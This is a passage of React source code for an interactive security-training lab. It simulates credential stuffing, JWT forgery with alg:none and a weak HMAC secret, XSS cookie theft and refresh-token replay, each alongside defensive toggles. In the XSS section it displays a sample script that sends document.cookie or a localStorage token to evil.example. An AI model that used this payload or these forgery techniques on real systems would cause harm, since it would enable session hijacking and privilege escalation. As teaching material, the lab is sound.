                    throttlingPolicy === mode.id
                      ? mode.id === 'progressive'
                        ? 'bg-emerald-500/20 text-emerald-300 border-emerald-500/40'
                        : mode.id === 'hard_lockout'
                        ? 'bg-amber-500/20 text-amber-300 border-amber-500/40'
                        : 'bg-rose-500/20 text-rose-300 border-rose-500/40'
                      : 'bg-slate-900 text-slate-400 border-slate-800 hover:text-slate-200'
                  }`}
                >
                  {mode.label}
                </button>
              ))}
            </div>
            <p className="text-[11px] text-slate-400">
              {throttlingPolicy === 'hard_lockout'
                ? 'Warning: Static lockouts after 5 failures let attackers intentionally lock out VIP/traveling users (DoS).'
                : throttlingPolicy === 'progressive'
                ? 'Optimal: Applies IP/ASN exponential backoff (HTTP 429) without locking legitimate user accounts.'
                : 'Unprotected: Attackers can spray thousands of credentials per minute.'}
            </p>
          </div>

          {/* Control 3: Risk-Based Step-Up MFA */}
          <div className="bg-slate-950/80 border border-slate-800 rounded-lg p-3.5 space-y-1.5">
            <div className="flex items-center justify-between">
              <span className="text-xs font-bold text-slate-200 flex items-center gap-1.5">
                <Users className="w-3.5 h-3.5 text-purple-400" />
                3. Risk-Based Step-Up Verification
              </span>
              <button
                onClick={() => setRiskStepUpEnabled(!riskStepUpEnabled)}
                className={`px-2.5 py-1 rounded text-xs font-mono font-semibold transition-colors ${
                  riskStepUpEnabled
                    ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40'
                    : 'bg-slate-800 text-slate-400 border border-slate-700'
                }`}
              >
                {riskStepUpEnabled ? 'ENABLED' : 'OFF'}
              </button>
            </div>
            <p className="text-[11px] text-slate-400">
              Triggers WebAuthn/MFA step-up challenge when sign-ins originate from unfamiliar ASNs or geolocations.
            </p>
          </div>
        </div>

        {/* RIGHT: LIVE SOC TELEMETRY & TRAFFIC SIMULATOR */}
        <div className="lg:col-span-7 bg-slate-900 border border-slate-800 rounded-xl p-5 flex flex-col justify-between space-y-4">
          {/* Action Toolbar */}
          <div className="flex flex-wrap items-center justify-between gap-2 border-b border-slate-800 pb-3">
            <div className="flex flex-wrap items-center gap-2">
              <button
                onClick={() => setIsStuffingActive(!isStuffingActive)}
                className={`flex items-center gap-2 px-3.5 py-2 rounded-lg font-bold text-xs transition-all ${
                  isStuffingActive
                    ? 'bg-rose-600 hover:bg-rose-500 text-white'
                    : 'bg-amber-500 hover:bg-amber-400 text-slate-950'
                }`}
              >
                {isStuffingActive ? (
                  <>
                    <Square className="w-3.5 h-3.5 fill-current" />
                    Stop Stuffing Attack
                  </>
                ) : (
                  <>
                    <Play className="w-3.5 h-3.5 fill-current" />
                    Launch Credential Stuffing Burst
                  </>
                )}
              </button>

              <button
                onClick={simulateTravelingEmployeeLogin}
                className="flex items-center gap-2 px-3.5 py-2 rounded-lg font-semibold text-xs bg-cyan-500/15 hover:bg-cyan-500/25 text-cyan-300 border border-cyan-500/40 transition-colors"
              >
                <Plane className="w-3.5 h-3.5" />
                Test Traveling Employee Login
              </button>
            </div>

            <button
              onClick={resetSocMetrics}
              className="px-2.5 py-1.5 rounded text-xs font-mono text-slate-400 hover:text-slate-200 bg-slate-950 border border-slate-800"
            >
              Clear Logs
            </button>
          </div>

          {/* Live Counters */}
          <div className="grid grid-cols-2 sm:grid-cols-4 gap-3">
            <div className="bg-slate-950 border border-slate-800 rounded-lg p-2.5">
              <div className="text-[10px] uppercase text-slate-500 font-semibold">Total Logins</div>
              <div className="font-mono text-lg font-bold text-white">{totalRequests}</div>
            </div>
            <div className="bg-slate-950 border border-slate-800 rounded-lg p-2.5">
              <div className="text-[10px] uppercase text-emerald-400 font-semibold">
                Blocked / Throttled
              </div>
              <div className="font-mono text-lg font-bold text-emerald-300">{blockedCount}</div>
            </div>
            <div className="bg-slate-950 border border-slate-800 rounded-lg p-2.5">
              <div className="text-[10px] uppercase text-rose-400 font-semibold">
                Account Takeovers
              </div>
              <div className="font-mono text-lg font-bold text-rose-400">{compromisedCount}</div>
            </div>
            <div className="bg-slate-950 border border-slate-800 rounded-lg p-2.5">
              <div className="text-[10px] uppercase text-cyan-400 font-semibold">Traveler UX</div>
              <div className="font-mono text-xs font-bold mt-1.5">
                {travelerStatus === 'idle' && <span className="text-slate-500">Not Tested</span>}
                {travelerStatus === 'allowed' && (
                  <span className="text-emerald-400">200 OK (Allowed)</span>
                )}
                {travelerStatus === 'stepup_verified' && (
                  <span className="text-cyan-300">200 OK (Step-Up)</span>
                )}
                {travelerStatus === 'locked_out_dos' && (
                  <span className="text-rose-400">423 LOCKED (DoS!)</span>
                )}
              </div>
            </div>
          </div>

          {/* Live Auth Log Stream */}
          <div className="bg-slate-950 border border-slate-800 rounded-lg p-3 h-64 overflow-y-auto font-mono text-[11px] space-y-1.5">
            {logs.length === 0 ? (
              <div className="text-slate-500 text-center py-12">
                No authentication events recorded. Start a burst or test a traveler login.
              </div>
            ) : (
              logs.map((log) => {
                const rowColor =
                  log.category === 'compromised' || log.category === 'legit_dos'
                    ? 'text-rose-300 bg-rose-950/30 border-rose-500/30'
                    : log.category === 'stepup'
                    ? 'text-cyan-300 bg-cyan-950/25 border-cyan-500/30'
                    : log.category === 'legit_ok'
                    ? 'text-emerald-300 bg-emerald-950/25 border-emerald-500/30'
                    : 'text-slate-300 bg-slate-900/70 border-slate-800/80';

                return (
                  <div
                    key={log.id}
                    className={`px-2.5 py-1.5 rounded border flex flex-wrap items-center justify-between gap-2 ${rowColor}`}
                  >
                    <div className="flex items-center gap-2">
                      <span className="text-slate-500">{log.timestamp}</span>
                      <span className="font-bold">{log.method}</span>
                      <span>{log.endpoint}</span>
                      <span className="text-amber-300">user={log.user}</span>
                      <span className="text-slate-400">ip={log.ip}</span>
                    </div>
                    <div className="flex items-center gap-2">
                      <span className="font-bold">status={log.status}</span>
                      <span className="opacity-90">reason={log.reason}</span>
                    </div>
                  </div>
                );
              })
            )}
          </div>

          <div className="flex items-start gap-2 text-[11px] text-slate-400 bg-slate-950/70 border border-slate-800 rounded-lg p-2.5">
            <Info className="w-4 h-4 text-cyan-400 shrink-0 mt-0.5" />
            <span>
              <strong>Recommended Defense-in-Depth:</strong> Enable <strong>k-Anonymity Breach Checks</strong> + <strong>429 Progressive Backoff</strong> + <strong>Risk-Based Step-Up Verification</strong>, then test both the botnet burst and the traveling employee login.
            </span>
          </div>
        </div>
      </div>
    </div>
  );
}

// ============================================================================
// MODULE 4: SESSION HIJACKING, JWT SECURITY & TOKEN ROTATION
// ============================================================================

interface ModuleFourEventLog {
  id: string;
  timestamp: string;
  endpoint: string;
  status: number;
  detail: string;
  severity: 'vulnerable' | 'blocked' | 'info';
}

function ModuleFourSessionJwtLab({
  progress,
  onMarkProgress
}: {
  progress: LabCompletionState;
  onMarkProgress: (key: keyof LabCompletionState) => void;
}) {
  // Part A: JWT Inspector & Tampering Lab State
  const [jwtAttackMode, setJwtAttackMode] = useState<'none_alg' | 'weak_secret'>('none_alg');
  const [tamperedRole, setTamperedRole] = useState<'student' | 'admin'>('admin');
  const [enforceAlgWhitelist, setEnforceAlgWhitelist] = useState<boolean>(false);
  const [strongSigningKey, setStrongSigningKey] = useState<boolean>(false);
  const [jwtVerdict, setJwtVerdict] = useState<{
    status: number;
    title: string;
    message: string;
    compromised: boolean;
  } | null>(null);

  // Part B: XSS Cookie Theft & Refresh Token Rotation State
  const [cookieDefenseMode, setCookieDefenseMode] = useState<'insecure_storage' | 'httponly_secure'>(
    'insecure_storage'
  );
  const [refreshRotationEnabled, setRefreshRotationEnabled] = useState<boolean>(false);
  const [tokenGeneration, setTokenGeneration] = useState<number>(1);
  const [stolenTokenGen, setStolenTokenGen] = useState<number | null>(null);
  const [familyRevoked, setFamilyRevoked] = useState<boolean>(false);
  const [sessionVerdict, setSessionVerdict] = useState<{
    status: number;
    title: string;
    message: string;
    compromised: boolean;
  } | null>(null);

  // Live Security Event Log for Module 04
  const [eventLogs, setEventLogs] = useState<ModuleFourEventLog[]>([
    {
      id: 'm4-init',
      timestamp: '11:15:02Z',
      endpoint: 'POST /auth/token',
      status: 200,
      detail: 'Issued initial JWT (sub=u_8841, role=student) & refresh_token_gen=1',
      severity: 'info'
    }
  ]);

  const appendEventLog = (
    endpoint: string,
    status: number,
    detail: string,
    severity: 'vulnerable' | 'blocked' | 'info'
  ) => {
    const ts = new Date().toISOString().split('T')[1].slice(0, 8) + 'Z';
    setEventLogs((prev) => [
      {
        id: `${Date.now()}-${Math.random().toString(36).slice(2, 6)}`,
        timestamp: ts,
        endpoint,
        status,
        detail,
        severity
      },
      ...prev.slice(0, 24)
    ]);
  };

  // Construct live decoded JWT parts
  const headerObj = useMemo(() => {
    if (jwtAttackMode === 'none_alg') {
      return { alg: 'none', typ: 'JWT' };
    }
    return { alg: strongSigningKey ? 'RS256' : 'HS256', typ: 'JWT' };
  }, [jwtAttackMode, strongSigningKey]);

  const payloadObj = useMemo(
    () => ({
      sub: 'u_8841',
      user: 'alice',
      role: tamperedRole,
      iat: 1796209200,
      exp: 1796212800
    }),
    [tamperedRole]
  );

  const signaturePreview = useMemo(() => {
    if (jwtAttackMode === 'none_alg') {
      return '';
    }
    const base = `${encodeBase64Url(headerObj)}.${encodeBase64Url(payloadObj)}`;
    const secretTag = strongSigningKey ? 'RSA_2048_PRIVATE_KEY' : 'secret123';
    return simulateFastHexHash(`${base}:${secretTag}`, 32);
  }, [jwtAttackMode, headerObj, payloadObj, strongSigningKey]);

  // Execute JWT Forgery / Verification Test
  const testForgedJwt = () => {
    if (jwtAttackMode === 'none_alg') {
      if (!enforceAlgWhitelist) {
        const result = {
          status: 200,
          title: '200 OK — Admin Access Granted [VULNERABLE]',
          message:
            'Server accepted unsigned header ("alg": "none") without verifying a cryptographic signature, trusting role="admin"!',
          compromised: true
        };
        setJwtVerdict(result);
        appendEventLog(
          'GET /api/admin/users',
          200,
          'JWT alg="none" accepted! Privilege escalation to role=admin',
          'vulnerable'
        );
      } else {
        const result = {
          status: 401,
          title: '401 Unauthorized — Algorithm Rejected [BLOCKED]',
          message:
            'Strict algorithm allowlist rejected "alg": "none". Tokens must be signed with RS256/ES256.',
          compromised: false
        };
        setJwtVerdict(result);
        appendEventLog(
          'GET /api/admin/users',
          401,
          'Blocked JWT tampering: alg="none" violates server allowlist',
          'blocked'
        );
        if (tamperedRole === 'admin') {
          onMarkProgress('module4BlockedJwtTamper');
        }
      }
    } else {
      if (!strongSigningKey) {
        const result = {
          status: 200,
          title: '200 OK — Forged HS256 Signature Accepted [VULNERABLE]',
          message:
            'Attacker cracked the weak HMAC secret ("secret123") offline in 0.4s and signed a forged token with role="admin".',
          compromised: true
        };
        setJwtVerdict(result);
        appendEventLog(
          'GET /api/admin/users',
          200,
          'Weak HS256 secret cracked ("secret123") -> Forged admin JWT accepted',
          'vulnerable'
        );
      } else {
        const result = {
          status: 401,
          title: '401 Unauthorized — Invalid Signature [BLOCKED]',
          message:
            'Attacker forged signature using guessed HMAC secret, but server verified against its 2048-bit RS256 public key and rejected the token.',
          compromised: false
        };
        setJwtVerdict(result);
        appendEventLog(
          'GET /api/admin/users',
          401,
          'Blocked forged JWT: RS256 cryptographic signature verification failed',
          'blocked'
        );
        if (tamperedRole === 'admin') {
          onMarkProgress('module4BlockedJwtTamper');
        }
      }
    }
  };

  // Part B Actions: Simulate XSS Exfiltration & Refresh Token Replay
  const simulateXssPayload = () => {
    if (cookieDefenseMode === 'insecure_storage') {
      setStolenTokenGen(tokenGeneration);
      setSessionVerdict({
        status: 200,
        title: 'XSS Exfiltration Succeeded — Token Stolen [VULNERABLE]',
        message: `document.cookie / localStorage exposed refresh_token_gen=${tokenGeneration} to https://evil.example/steal! Attacker now holds a copy.`,
        compromised: true
      });
      appendEventLog(
        'XSS -> GET evil.example/steal',
        200,
        `Exfiltrated readable token (refresh_token_gen=${tokenGeneration}) from browser JS context`,
        'vulnerable'
      );
    } else {
      setSessionVerdict({
        status: 403,
        title: 'XSS Cookie Read Blocked — HttpOnly Active [BLOCKED]',
        message:
          'document.cookie returned "" (empty string). HttpOnly + Secure + SameSite=Strict prevented JavaScript from reading the session cookie.',
        compromised: false
      });
      appendEventLog(
        'XSS -> document.cookie',
        403,
        'HttpOnly flag blocked JS access to refresh_token cookie',
        'blocked'
      );
      onMarkProgress('module4BlockedSessionTheft');
    }
  };

  const simulateLegitimateRefresh = () => {
    if (familyRevoked) {
      setSessionVerdict({
        status: 401,
        title: '401 Unauthorized — Session Family Revoked',
        message:
          'Entire token family was invalidated after reuse detection. User must re-authenticate with MFA.',
        compromised: false
      });
      return;
    }

    const nextGen = tokenGeneration + 1;
    setTokenGeneration(nextGen);
    setSessionVerdict({
      status: 200,
      title: refreshRotationEnabled
        ? `Rotated Refresh Token -> Gen #${nextGen}`
        : `Refreshed Access Token (Static Gen #${tokenGeneration})`,
      message: refreshRotationEnabled
        ? `Old refresh token Gen #${tokenGeneration} invalidated; new single-use Gen #${nextGen} issued.`
        : 'Rotation is OFF: old refresh token remains valid alongside any stolen copies.',
      compromised: false
    });
    appendEventLog(
      'POST /auth/refresh (Legit User)',
      200,
      refreshRotationEnabled
        ? `Rotated refresh_token_gen=${tokenGeneration} -> gen=${nextGen}`
        : `Issued new access token without rotating gen=${tokenGeneration}`,
      'info'
    );
  };

  const simulateAttackerReplay = () => {
    const replayGen = stolenTokenGen ?? 1;

    if (familyRevoked) {
      setSessionVerdict({
        status: 401,
        title: '401 Unauthorized — Token Family Already Revoked [BLOCKED]',
        message: 'Attacker replay rejected; session family remains locked until fresh MFA login.',
        compromised: false
      });
      return;
    }

    if (refreshRotationEnabled && replayGen < tokenGeneration) {
      setFamilyRevoked(true);
      setSessionVerdict({
        status: 401,
        title: '401 REUSE DETECTED — Entire Token Family Revoked [BLOCKED]',
        message: `Attacker replayed spent refresh token Gen #${replayGen} (current is Gen #${tokenGeneration}). Server detected replay, revoked the entire session family, and terminated the attacker!`,
        compromised: false
      });
      appendEventLog(
        'POST /auth/refresh (Attacker Replay)',
        401,
        `CRITICAL: Spent token gen=${replayGen} replayed! Revoked entire session family`,
        'blocked'
      );
      onMarkProgress('module4BlockedSessionTheft');
    } else {
      setSessionVerdict({
        status: 200,
        title: '200 OK — Attacker Hijacked Session via Token Replay [VULNERABLE]',
        message:
          refreshRotationEnabled
            ? `Attacker used Gen #${replayGen} before the legitimate user rotated it. Try clicking "Legitimate Client Refresh" first to trigger rotation, then replay the stolen token!`
            : `Without Refresh Token Rotation, stolen Gen #${replayGen} never expires on use—attacker minted a fresh admin access token.`,
        compromised: true
      });
      appendEventLog(
        'POST /auth/refresh (Attacker Replay)',
        200,
        `Attacker minted valid access token using stolen refresh_token_gen=${replayGen}`,
        'vulnerable'
      );
    }
  };

  const resetSessionLab = () => {
    setTokenGeneration(1);
    setStolenTokenGen(null);
    setFamilyRevoked(false);
    setSessionVerdict(null);
    appendEventLog('POST /auth/login (Reset)', 200, 'Reset session family to refresh_token_gen=1', 'info');
  };

  return (
    <div className="space-y-6">
      {/* MODULE 04 HEADER & OBJECTIVES */}
      <div className="bg-slate-900/90 border border-slate-800 rounded-xl p-4 sm:p-5 flex flex-col lg:flex-row lg:items-center justify-between gap-4">
        <div className="space-y-1">
          <div className="flex items-center gap-2 text-cyan-400 text-xs font-mono uppercase tracking-wider">
            <FileCode2 className="w-4 h-4" />
            <span>Module 04 // Post-Authentication Token &amp; Session Hardening</span>
          </div>
          <h2 className="text-lg sm:text-xl font-bold text-white">
            Session Hijacking, JWT Security &amp; Refresh Token Rotation
          </h2>
          <p className="text-xs sm:text-sm text-slate-400 max-w-3xl">
            Once a user authenticates, attackers target bearer tokens and session cookies. Inspect decoded JWT claims, test <span className="font-mono text-amber-300">alg: &quot;none&quot;</span> and weak HMAC forgeries, and defend sessions against XSS theft with <span className="font-mono text-emerald-300">HttpOnly</span> cookies and rotating refresh tokens.
          </p>
        </div>

        {/* Checklist */}
        <div className="bg-slate-950/90 border border-slate-800 rounded-lg p-3 space-y-1.5 min-w-[285px]">
          <div className="text-[11px] font-semibold uppercase tracking-wider text-slate-400">
            Module Objectives
          </div>
          <div className="flex items-center gap-2 text-xs">
            {progress.module4BlockedJwtTamper ? (
              <CheckCircle2 className="w-4 h-4 text-emerald-400 shrink-0" />
            ) : (
              <div className="w-4 h-4 rounded-full border border-slate-600 shrink-0" />
            )}
            <span className={progress.module4BlockedJwtTamper ? 'text-slate-200' : 'text-slate-400'}>
              Block forged admin JWT (alg:none or weak key)
            </span>
          </div>
          <div className="flex items-center gap-2 text-xs">
            {progress.module4BlockedSessionTheft ? (
              <CheckCircle2 className="w-4 h-4 text-emerald-400 shrink-0" />
            ) : (
              <div className="w-4 h-4 rounded-full border border-slate-600 shrink-0" />
            )}
            <span className={progress.module4BlockedSessionTheft ? 'text-slate-200' : 'text-slate-400'}>
              Block XSS cookie theft or refresh token reuse
            </span>
          </div>
        </div>
      </div>

      {/* SECTION 1: INTERACTIVE JWT INSPECTOR & TAMPERING LAB */}
      <div className="bg-slate-900 border border-slate-800 rounded-xl p-5 space-y-5">
        <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3 border-b border-slate-800 pb-3">
          <div>
            <h3 className="text-sm sm:text-base font-bold text-white flex items-center gap-2">
              <Key className="w-4 h-4 text-cyan-400" />
              1. Interactive JWT Token Inspector &amp; Tampering Lab
            </h3>
            <p className="text-xs text-slate-400 mt-0.5">
              Modify JWT header/payload claims to escalate privileges from <code className="text-cyan-300">student</code> to <code className="text-rose-300">admin</code>, then toggle server verification controls.
            </p>
          </div>

          <div className="flex items-center bg-slate-950 p-1 rounded-lg border border-slate-800 text-xs font-mono">
            <button
              onClick={() => {
                setJwtAttackMode('none_alg');
                setJwtVerdict(null);
              }}
              className={`px-3 py-1.5 rounded-md transition-colors ${
                jwtAttackMode === 'none_alg'
                  ? 'bg-amber-500/20 text-amber-300 border border-amber-500/40'
                  : 'text-slate-400 hover:text-slate-200'
              }`}
            >
              Attack A: alg: &quot;none&quot;
            </button>
            <button
              onClick={() => {
                setJwtAttackMode('weak_secret');
                setJwtVerdict(null);
              }}
              className={`px-3 py-1.5 rounded-md transition-colors ${
                jwtAttackMode === 'weak_secret'
                  ? 'bg-amber-500/20 text-amber-300 border border-amber-500/40'
                  : 'text-slate-400 hover:text-slate-200'
              }`}
            >
              Attack B: Weak HMAC Secret
            </button>
          </div>
        </div>

        <div className="grid grid-cols-1 lg:grid-cols-12 gap-5">
          {/* Decoded JWT Parts */}
          <div className="lg:col-span-7 space-y-3">
            <div className="bg-slate-950 border border-slate-800 rounded-lg p-3 font-mono text-[11px] break-all leading-relaxed">
              <div className="text-[10px] uppercase tracking-wider text-slate-500 mb-1">
                Encoded Bearer Token (Authorization: Bearer &lt;token&gt;)
              </div>
              <span className="text-rose-400">{encodeBase64Url(headerObj)}</span>
              <span className="text-slate-500">.</span>
              <span className="text-purple-400">{encodeBase64Url(payloadObj)}</span>
              <span className="text-slate-500">.</span>
              <span className="text-cyan-400">
                {signaturePreview || '<empty_stripped_signature>'}
              </span>
            </div>

            <div className="grid grid-cols-1 sm:grid-cols-3 gap-3 font-mono text-xs">
              <div className="bg-slate-950 border border-rose-500/30 rounded-lg p-3">
                <div className="text-[10px] uppercase text-rose-400 font-bold mb-1.5">
                  Header (Algorithm)
                </div>
                <pre className="text-rose-200 text-[11px] overflow-x-auto">
                  {JSON.stringify(headerObj, null, 2)}
                </pre>
              </div>

              <div className="bg-slate-950 border border-purple-500/30 rounded-lg p-3">
                <div className="flex items-center justify-between mb-1.5">
                  <span className="text-[10px] uppercase text-purple-400 font-bold">
                    Payload (Claims)
                  </span>
                  <button
                    onClick={() =>
                      setTamperedRole((r) => (r === 'student' ? 'admin' : 'student'))
                    }
                    className="px-1.5 py-0.5 text-[10px] rounded bg-purple-500/20 text-purple-200 border border-purple-500/40 hover:bg-purple-500/30"
                  >
                    role: {tamperedRole}
                  </button>
                </div>
                <pre className="text-purple-200 text-[11px] overflow-x-auto">
                  {JSON.stringify(payloadObj, null, 2)}
                </pre>
              </div>

              <div className="bg-slate-950 border border-cyan-500/30 rounded-lg p-3">
                <div className="text-[10px] uppercase text-cyan-400 font-bold mb-1.5">
                  Signature Status
                </div>
                <div className="text-[11px] text-cyan-200 break-all">
                  {jwtAttackMode === 'none_alg'
                    ? 'UNSIGNED (Trailing dot "." with 0 signature bytes)'
                    : strongSigningKey
                    ? 'Forged with guessed HMAC key (Mismatch vs RS256)'
                    : 'Signed with cracked weak key: "secret123"'}
                </div>
              </div>
            </div>
          </div>

          {/* Server Verification Controls & Verdict */}
          <div className="lg:col-span-5 bg-slate-950/80 border border-slate-800 rounded-xl p-4 flex flex-col justify-between space-y-4">
            <div className="space-y-3">
              <div className="text-xs font-bold uppercase tracking-wider text-slate-300 flex items-center gap-2">
                <Shield className="w-4 h-4 text-emerald-400" />
                API Gateway JWT Verification Policy
              </div>

              <div className="flex items-center justify-between gap-2 bg-slate-900 border border-slate-800 rounded-lg p-2.5">
                <div>
                  <div className="text-xs font-semibold text-slate-200">
                    Strict Algorithm Whitelist
                  </div>
                  <div className="text-[11px] text-slate-400">
                    Rejects <code className="text-amber-300">alg: &quot;none&quot;</code> &amp; algorithm confusion
                  </div>
                </div>
                <button
                  onClick={() => {
                    setEnforceAlgWhitelist(!enforceAlgWhitelist);
                    setJwtVerdict(null);
                  }}
                  className={`px-2.5 py-1 rounded font-mono text-xs font-semibold ${
                    enforceAlgWhitelist
                      ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40'
                      : 'bg-slate-800 text-slate-400 border border-slate-700'
                  }`}
                >
                  {enforceAlgWhitelist ? 'ON' : 'OFF'}
                </button>
              </div>

              <div className="flex items-center justify-between gap-2 bg-slate-900 border border-slate-800 rounded-lg p-2.5">
                <div>
                  <div className="text-xs font-semibold text-slate-200">
                    Strong RS256 / 256-bit Key
                  </div>
                  <div className="text-[11px] text-slate-400">
                    Replaces guessable secret with asymmetric keypair
                  </div>
                </div>
                <button
                  onClick={() => {
                    setStrongSigningKey(!strongSigningKey);
                    setJwtVerdict(null);
                  }}
                  className={`px-2.5 py-1 rounded font-mono text-xs font-semibold ${
                    strongSigningKey
                      ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40'
                      : 'bg-slate-800 text-slate-400 border border-slate-700'
                  }`}
                >
                  {strongSigningKey ? 'ON' : 'OFF'}
                </button>
              </div>
            </div>

            <button
              onClick={testForgedJwt}
              className="w-full py-2.5 px-4 rounded-lg bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-bold text-xs flex items-center justify-center gap-2 transition-colors"
            >
              <Play className="w-3.5 h-3.5 fill-current" />
              Send Forged JWT to /api/admin/users
            </button>

            {jwtVerdict && (
              <div
                className={`p-3 rounded-lg border text-xs space-y-1 ${
                  jwtVerdict.compromised
                    ? 'bg-rose-950/30 border-rose-500/40 text-rose-200'
                    : 'bg-emerald-950/30 border-emerald-500/40 text-emerald-200'
                }`}
              >
                <div className="font-bold flex items-center gap-1.5">
                  {jwtVerdict.compromised ? (
                    <ShieldAlert className="w-4 h-4 text-rose-400 shrink-0" />
                  ) : (
                    <ShieldCheck className="w-4 h-4 text-emerald-400 shrink-0" />
                  )}
                  <span>{jwtVerdict.title}</span>
                </div>
                <p className="text-[11px] opacity-90 leading-relaxed">{jwtVerdict.message}</p>
              </div>
            )}
          </div>
        </div>
      </div>

      {/* SECTION 2: XSS COOKIE THEFT & REFRESH TOKEN ROTATION SIMULATOR */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
        <div className="lg:col-span-7 bg-slate-900 border border-slate-800 rounded-xl p-5 space-y-4">
          <div className="flex flex-wrap items-center justify-between gap-2 border-b border-slate-800 pb-3">
            <div>
              <h3 className="text-sm sm:text-base font-bold text-white flex items-center gap-2">
                <Cookie className="w-4 h-4 text-amber-400" />
                2. XSS Cookie Theft &amp; Refresh Token Rotation
              </h3>
              <p className="text-xs text-slate-400 mt-0.5">
                Test how <code className="text-emerald-300">HttpOnly</code> flags stop XSS token theft and how refresh token rotation detects replay attacks.
              </p>
            </div>
            <button
              onClick={resetSessionLab}
              className="flex items-center gap-1 px-2.5 py-1 rounded text-[11px] font-mono bg-slate-950 hover:bg-slate-800 text-slate-300 border border-slate-800"
            >
              <RotateCcw className="w-3 h-3" />
              Reset Session
            </button>
          </div>

          <div className="bg-slate-950 border border-rose-500/30 rounded-lg p-3 font-mono text-[11px] space-y-1">
            <div className="text-rose-400 flex items-center gap-1.5 font-semibold">
              <Bug className="w-3.5 h-3.5" />
              Injected Stored-XSS Exfiltration Probe:
            </div>
            <div className="text-slate-300 overflow-x-auto">
              &lt;script&gt;fetch(&apos;https://evil.example/steal?c=&apos; + encodeURIComponent(document.cookie || localStorage.getItem(&apos;rt&apos;)))&lt;/script&gt;
            </div>
          </div>

          <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
            <div className="bg-slate-950/80 border border-slate-800 rounded-lg p-3 space-y-2">
              <div className="text-xs font-bold text-slate-200">Cookie Storage Flags</div>
              <div className="grid grid-cols-2 gap-1.5">
                <button
                  onClick={() => setCookieDefenseMode('insecure_storage')}
                  className={`py-1.5 px-2 rounded text-[11px] font-mono border ${
                    cookieDefenseMode === 'insecure_storage'
                      ? 'bg-rose-500/20 text-rose-300 border-rose-500/40'
                      : 'bg-slate-900 text-slate-400 border-slate-800'
                  }`}
                >
                  localStorage / JS
                </button>
                <button
                  onClick={() => setCookieDefenseMode('httponly_secure')}
                  className={`py-1.5 px-2 rounded text-[11px] font-mono border ${
                    cookieDefenseMode === 'httponly_secure'
                      ? 'bg-emerald-500/20 text-emerald-300 border-emerald-500/40'
                      : 'bg-slate-900 text-slate-400 border-slate-800'
                  }`}
                >
                  HttpOnly + Strict
                </button>
              </div>
              <div className="text-[11px] text-slate-400">
                {cookieDefenseMode === 'httponly_secure'
                  ? 'Set-Cookie: rt=...; HttpOnly; Secure; SameSite=Strict'
                  : 'Accessible via window.localStorage & document.cookie'}
              </div>
            </div>

            <div className="bg-slate-950/80 border border-slate-800 rounded-lg p-3 space-y-2">
              <div className="flex items-center justify-between">
                <span className="text-xs font-bold text-slate-200">Refresh Token Rotation</span>
                <button
                  onClick={() => setRefreshRotationEnabled(!refreshRotationEnabled)}
                  className={`px-2.5 py-0.5 rounded font-mono text-xs font-semibold ${
                    refreshRotationEnabled
                      ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40'
                      : 'bg-slate-800 text-slate-400 border border-slate-700'
                  }`}
                >
                  {refreshRotationEnabled ? 'ENABLED' : 'OFF'}
                </button>
              </div>
              <div className="font-mono text-[11px] text-slate-300">
                Active Server Gen: <span className="text-cyan-300">#{tokenGeneration}</span> | Status:{' '}
                <span className={familyRevoked ? 'text-rose-400 font-bold' : 'text-emerald-400'}>
                  {familyRevoked ? 'REVOKED' : 'ACTIVE'}
                </span>
              </div>
              <div className="text-[11px] text-slate-400">
                Revokes entire session family if a spent token is replayed.
              </div>
            </div>
          </div>

          <div className="flex flex-wrap gap-2 pt-1">
            <button
              onClick={simulateXssPayload}
              className="px-3.5 py-2 rounded-lg bg-amber-500 hover:bg-amber-400 text-slate-950 font-bold text-xs transition-colors"
            >
              1. Execute XSS Cookie Theft
            </button>
            <button
              onClick={simulateLegitimateRefresh}
              className="px-3.5 py-2 rounded-lg bg-cyan-500/15 hover:bg-cyan-500/25 text-cyan-300 border border-cyan-500/40 font-semibold text-xs transition-colors"
            >
              2. Legitimate Client Refresh
            </button>
            <button
              onClick={simulateAttackerReplay}
              className="px-3.5 py-2 rounded-lg bg-rose-500/20 hover:bg-rose-500/30 text-rose-300 border border-rose-500/40 font-semibold text-xs transition-colors"
            >
              3. Attacker Replays Stolen Token
            </button>
          </div>

          {sessionVerdict && (
            <div
              className={`p-3 rounded-lg border text-xs space-y-1 ${
                sessionVerdict.compromised
                  ? 'bg-rose-950/30 border-rose-500/40 text-rose-200'
                  : 'bg-emerald-950/30 border-emerald-500/40 text-emerald-200'
              }`}
            >
              <div className="font-bold flex items-center gap-1.5">
                {sessionVerdict.compromised ? (
                  <ShieldAlert className="w-4 h-4 text-rose-400 shrink-0" />
                ) : (
                  <ShieldCheck className="w-4 h-4 text-emerald-400 shrink-0" />
                )}
                <span>{sessionVerdict.title}</span>
              </div>
              <p className="text-[11px] opacity-90 leading-relaxed">{sessionVerdict.message}</p>
            </div>
          )}
        </div>

        {/* RIGHT: LIVE MODULE 04 SECURITY EVENT LOG */}
        <div className="lg:col-span-5 bg-slate-900 border border-slate-800 rounded-xl p-5 flex flex-col justify-between space-y-3">
          <div className="flex items-center justify-between border-b border-slate-800 pb-3">
            <h3 className="text-sm font-bold text-white flex items-center gap-2">
              <Terminal className="w-4 h-4 text-cyan-400" />
              Token &amp; Session Audit Telemetry
            </h3>
            <button
              onClick={() => setEventLogs([])}
              className="text-[11px] font-mono text-slate-400 hover:text-slate-200"
            >
              Clear
            </button>
          </div>

          <div className="bg-slate-950 border border-slate-800 rounded-lg p-3 h-[330px] overflow-y-auto font-mono text-[11px] space-y-2">
            {eventLogs.length === 0 ? (
              <div className="text-slate-500 text-center py-12">
                No session or JWT events recorded yet.
              </div>
            ) : (
              eventLogs.map((ev) => {
                const style =
                  ev.severity === 'vulnerable'
                    ? 'bg-rose-950/30 border-rose-500/30 text-rose-200'
                    : ev.severity === 'blocked'
                    ? 'bg-emerald-950/30 border-emerald-500/30 text-emerald-200'
                    : 'bg-slate-900/80 border-slate-800 text-slate-300';

                return (
                  <div key={ev.id} className={`p-2 rounded border space-y-1 ${style}`}>
                    <div className="flex items-center justify-between text-[10px]">
                      <span className="text-slate-400">{ev.timestamp}</span>
                      <span className="font-bold">HTTP {ev.status}</span>
                    </div>
                    <div className="text-cyan-300 font-semibold">{ev.endpoint}</div>
